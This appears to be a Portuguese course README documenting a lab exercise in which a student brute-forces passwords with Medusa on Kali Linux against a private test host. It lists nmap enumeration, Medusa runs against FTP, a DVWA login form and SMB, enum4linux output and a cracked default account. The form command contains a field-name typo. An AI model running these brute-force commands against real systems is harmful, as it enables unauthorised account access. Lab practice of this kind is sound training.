# cyber
Repositório para exibição dos projetos referentes ao Santander 2025
Dentro desse repositório estarei postando o resultados do  curso Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux.
Para execuçã da atividade o primeiro passo realizado foi a enumeração.

Enumeração: Utilizando o nmap
--> nmap -sV -p 21,22,80,445,139 192.168.15.141

Testes:
1. FTP:
Utilizando o medusa para quebra de senha utilizando o protocolo ftp:
--> medusa -h 192.168.15.141 -U users.txt -P pass.txt -M ftp -t 6

2. Formulario HTTP
--> medusa -h 192.168.15.141 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'usernmame=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6

3. SMB
Enumerando usuários com enum4linux
--> enum4linux -a 192.168.15.141 | tee enum4_output.txt
Executando a varredura com o medusa
--> medusa -h 192.168.15.141 -U users.txt -P pass.txt -M smbnt -t 2 -T 50 (02 usuarios e 50 hosts)
Saída: 2025-10-18 09:18:07 ACCOUNT FOUND: [smbnt] Host: 192.168.15.141 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
Testando: smbclient -L //192.168.15.141 -U msfadmin

Os arquivos usados foram:
users.txt 
pass.txt
enum4_output.txt

